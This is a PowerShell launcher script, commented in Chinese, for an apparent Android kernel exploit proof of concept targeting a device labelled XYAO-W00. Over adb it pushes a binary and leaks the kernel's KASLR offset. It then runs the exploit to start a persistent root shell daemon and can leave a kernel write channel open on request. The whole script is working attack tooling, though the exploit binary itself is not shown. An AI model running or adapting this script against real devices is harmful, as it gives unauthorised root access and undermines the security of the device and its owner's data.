#!/usr/bin/env pwsh
# XYAO-W00 GhostLock 移植 —— PoC #2：查验后起「持久 root shell daemon」（本 boot 内有效）
# 用法（PowerShell 7）:  pwsh -File .\scripts\poc-shell.ps1 [-Serial 序列号] [-KeepLeak] [-TraceLog]
#   设备：默认 $env:ANDROID_SERIAL（或 -Serial）；都不给时 adb 自动选唯一设备
#   -KeepLeak：不还原残留的内核写通道（默认会把 user/admin_reserve_kbytes 等 ctl_table 还原）
#   -TraceLog：开启设备侧 XYAO_VERBOSE=1 底层调试输出（默认关闭，保持终端输出整洁）
# 成功后再用 scripts\poc-shell-client.ps1 或:  adb shell /data/local/tmp/xyao-poc-shell --client
param([string]$Serial = '', [switch]$KeepLeak, [switch]$TraceLog)
chcp 65001 | Out-Null
[Console]::OutputEncoding = [System.Text.Encoding]::UTF8
$OutputEncoding = [System.Text.Encoding]::UTF8
$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent $PSScriptRoot
$name = 'xyao-poc-shell'
$bin  = Join-Path $root "bin\$name"
$logdir = Join-Path $root 'logs'
New-Item -ItemType Directory -Force -Path $logdir | Out-Null

if (-not $Serial) { $Serial = $env:ANDROID_SERIAL }
$adbArgs = @(); if ($Serial) { $adbArgs = @('-s', $Serial) }

$st = (& adb devices | Out-String)
if ($Serial) { $online = $st -match ([regex]::Escape($Serial) + '\s+device') } else { $online = $st -match '\sdevice\s' }
if (-not $online) { Write-Host '[-] 设备不在线，请检查 USB 连接与 adb devices'; exit 1 }

# 默认分核写死 CPU 4/8（src/prim/prim.cpp），不允许的 CPU 会让 sched_setaffinity 失败并静默继续未分核。
$cpuLine = (& adb @adbArgs shell 'grep "^Cpus_allowed_list:" /proc/self/status' 2>&1 | Out-String).Trim()
if ($cpuLine -notmatch '^Cpus_allowed_list:') { Write-Host '[-] 读不到 Cpus_allowed_list，无法确认分核所需的 CPU 4/8'; exit 1 }
$cpuSpec = ($cpuLine -replace '^Cpus_allowed_list:\s*', '').Trim()
$allowedCpus = @()
foreach ($part in ($cpuSpec -split ',')) {
    if ($part -match '^(\d+)-(\d+)$') { $allowedCpus += [int]$Matches[1]..[int]$Matches[2] }
    elseif ($part -match '^\d+$') { $allowedCpus += [int]$part }
}
if (($allowedCpus -notcontains 4) -or ($allowedCpus -notcontains 8)) { Write-Host "[-] Cpus_allowed_list 不包含分核所需的 CPU 4/8: $cpuSpec"; exit 1 }

$md5 = (Get-FileHash -LiteralPath $bin -Algorithm MD5).Hash.ToLower()
& adb @adbArgs push $bin "/data/local/tmp/$name" | Out-Null
& adb @adbArgs shell "chmod 755 /data/local/tmp/$name"
$dev = (& adb @adbArgs shell "md5sum /data/local/tmp/$name" | Out-String)
if ($dev -notmatch $md5) { Write-Host "[-] 二进制推送校验失败 (md5 不一致): $dev"; exit 1 }
Write-Host "[*] 二进制推送校验通过 (md5=$md5, 可用核心=$cpuSpec)"

$o = (& adb @adbArgs shell "LEAK_ONLY=1 /data/local/tmp/$name" | Out-String)
if ($o -notmatch '\(0x([0-9a-fA-F]+) B\)') { Write-Host '[-] KASLR 偏移探测 (LEAK_ONLY) 失败:'; Write-Host $o; exit 1 }
$slide = $Matches[1]
Write-Host "[*] 已获取 KASLR 偏移: slide=0x$slide"

$ts  = Get-Date -Format 'yyyyMMdd-HHmmss'
$log = Join-Path $logdir "poc-shell-$ts.log"
Write-Host "[*] 开始执行持久 root shell PoC (日志将实时保存至 $log)..."
$kl = if ($KeepLeak) { 'XYAO_KEEP_LEAK=1 ' } else { '' }
# 与设备端 src/tools.cpp:poc_verbose() 保持一致：优先 XYAO_VERBOSE，空/未设时回退 VERBOSE。
$envVerboseVal = if ($env:XYAO_VERBOSE) { $env:XYAO_VERBOSE } else { $env:VERBOSE }
$verbose = [bool]($TraceLog -or ($envVerboseVal -and $envVerboseVal -ne '0'))
$vb = if ($verbose) { 'XYAO_VERBOSE=1 ' } else { '' }
$lines = [System.Collections.Generic.List[string]]::new()
$sw = [System.IO.StreamWriter]::new($log, $false, [System.Text.UTF8Encoding]::new($false))
$sw.AutoFlush = $true
$prevEAP = $ErrorActionPreference
$ErrorActionPreference = 'Continue'
try {
    & adb @adbArgs shell "${kl}${vb}XYAO_POC_SHELL=1 SLIDE=0x$slide /data/local/tmp/$name" 2>&1 | ForEach-Object {
        $line = "$_".TrimEnd()
        $sw.WriteLine($line)
        $lines.Add($line)
        if ($line.Trim() -ne '' -and ($verbose -or $line -notmatch '\[DBG\]')) {
            Write-Host $line
        }
    }
} finally {
    $ErrorActionPreference = $prevEAP
    $sw.Dispose()
}
$out = $lines -join "`n"
if ($out -match '\[persist\] daemon pid') {
    Write-Host "[+] PASS: root shell daemon 已就绪 -- 完整日志: $log"
    Write-Host "    下一步（交互终端）: pwsh -File .\scripts\poc-shell-client.ps1"
    Write-Host "    下一步（单条命令）: pwsh -File .\scripts\poc-shell-client.ps1 -Cmd 'id'"
    exit 0
}
Write-Host "[-] FAIL: 未检测到 daemon pid（设备通常会自动重启，待上线后再试；若持续卡死请强行重启）-- 完整日志: $log"
exit 2
